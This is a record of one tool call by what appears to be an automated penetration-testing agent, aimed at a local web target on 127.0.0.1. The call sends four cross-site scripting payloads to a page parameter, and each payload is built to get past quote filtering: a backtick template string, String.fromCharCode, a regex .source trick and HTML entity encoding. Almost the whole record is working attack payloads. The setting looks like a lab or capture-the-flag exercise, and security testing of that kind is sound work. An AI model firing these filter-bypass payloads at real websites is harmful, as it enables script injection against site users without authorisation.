# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"xss_bypass_multi_payload","tool_compose_payload":"[{\"call_id\":\"backtick_template\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=alert(`XSS`) 测试模板字符串绕过引号过滤\",\"depends_on\":[],\"params\":{\"url\":\"http://127.0.0.1:32800/page\",\"method\":\"GET\",\"query-params\":\"name=alert(`XSS`)\",\"timeout\":10,\"redirect-times\":3}},{\"call_id\":\"fromCharCode\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=alert(String.fromCharCode(88,83,83)) 无引号绕过\",\"depends_on\":[],\"params\":{\"url\":\"http://127.0.0.1:32800/page\",\"method\":\"GET\",\"query-params\":\"name=alert(String.fromCharCode(88,83,83))\",\"timeout\":10,\"redirect-times\":3}},{\"call_id\":\"regex_source\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=alert(/XSS/.source) 正则绕过\",\"depends_on\":[],\"params\":{\"url\":\"http://127.0.0.1:32800/page\",\"method\":\"GET\",\"query-params\":\"name=alert(/XSS/.source)\",\"timeout\":10,\"redirect-times\":3}},{\"call_id\":\"html_entity\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=alert(\u0026#39;XSS\u0026#39;) HTML实体编码绕过\",\"depends_on\":[],\"params\":{\"url\":\"http://127.0.0.1:32800/page\",\"method\":\"GET\",\"query-params\":\"name=alert(\u0026#39;XSS\u0026#39;)\",\"timeout\":10,\"redirect-times\":3}}]"}
```

